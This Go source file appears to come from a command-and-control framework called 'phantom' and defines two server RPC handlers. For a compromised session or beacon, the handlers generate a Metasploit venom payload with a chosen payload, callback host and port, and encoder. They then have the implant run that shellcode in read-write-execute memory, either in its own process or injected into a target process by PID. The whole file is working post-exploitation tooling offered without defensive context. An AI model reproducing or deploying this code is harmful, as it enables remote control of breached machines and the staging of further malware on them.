package rpc


import (
	"context"

	"github.com/cryptdefender3232/phantom/protobuf/clientpb"
	"github.com/cryptdefender3232/phantom/protobuf/commonpb"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"github.com/cryptdefender3232/phantom/server/core"
	"github.com/cryptdefender3232/phantom/server/db"
	"github.com/cryptdefender3232/phantom/server/log"
	"github.com/cryptdefender3232/phantom/server/msf"
)

var (
	msfLog = log.NamedLogger("rpc", "msf")
)

func (rpc *Server) Msf(ctx context.Context, req *clientpb.MSFReq) (*phantompb.Task, error) {
	var os string
	var arch string

	if req == nil || req.Request == nil {
		return nil, ErrMissingRequestField
	}

	if !req.Request.Async {
		session := core.Sessions.Get(req.Request.SessionID)
		if session == nil {
			return nil, ErrInvalidSessionID
		}
		os = session.OS
		arch = session.Arch
	} else {
		beacon, err := db.BeaconByID(req.Request.BeaconID)
		if err != nil {
			msfLog.Errorf("%s\n", err)
			return nil, ErrDatabaseFailure
		}
		if beacon == nil {
			return nil, ErrInvalidBeaconID
		}
		os = beacon.OS
		arch = beacon.Arch
	}

	rawPayload, err := msf.VenomPayload(msf.VenomConfig{
		Os:         os,
		Arch:       msf.Arch(arch),
		Payload:    req.Payload,
		LHost:      req.LHost,
		LPort:      uint16(req.LPort),
		Encoder:    req.Encoder,
		Iterations: int(req.Iterations),
		Format:     "raw",
	})
	if err != nil {
		rpcLog.Warnf("Error while generating msf payload: %v\n", err)
		return nil, rpcError(err)
	}
	taskReq := &phantompb.TaskReq{
		Encoder:  "raw",
		Data:     rawPayload,
		RWXPages: true,
		Request:  req.Request,
	}
	resp := &phantompb.Task{Response: &commonpb.Response{}}
	err = rpc.GenericHandler(taskReq, resp)
	if err != nil {
		return nil, rpcError(err)
	}
	return resp, nil
}

func (rpc *Server) MsfRemote(ctx context.Context, req *clientpb.MSFRemoteReq) (*phantompb.Task, error) {
	var os string
	var arch string

	if req == nil || req.Request == nil {
		return nil, ErrMissingRequestField
	}

	if !req.Request.Async {
		session := core.Sessions.Get(req.Request.SessionID)
		if session == nil {
			return nil, ErrInvalidSessionID
		}
		os = session.OS
		arch = session.Arch
	} else {
		beacon, err := db.BeaconByID(req.Request.BeaconID)
		if err != nil {
			msfLog.Errorf("%s\n", err)
			return nil, ErrDatabaseFailure
		}
		if beacon == nil {
			return nil, ErrInvalidBeaconID
		}
		os = beacon.OS
		arch = beacon.Arch
	}

	rawPayload, err := msf.VenomPayload(msf.VenomConfig{
		Os:         os,
		Arch:       msf.Arch(arch),
		Payload:    req.Payload,
		LHost:      req.LHost,
		LPort:      uint16(req.LPort),
		Encoder:    req.Encoder,
		Iterations: int(req.Iterations),
		Format:     "raw",
	})
	if err != nil {
		return nil, rpcError(err)
	}
	taskReq := &phantompb.TaskReq{
		Pid:      req.PID,
		Encoder:  "raw",
		Data:     rawPayload,
		RWXPages: true,
		Request:  req.Request,
	}
	resp := &phantompb.Task{Response: &commonpb.Response{}}
	err = rpc.GenericHandler(taskReq, resp)
	if err != nil {
		return nil, rpcError(err)
	}
	return resp, nil
}
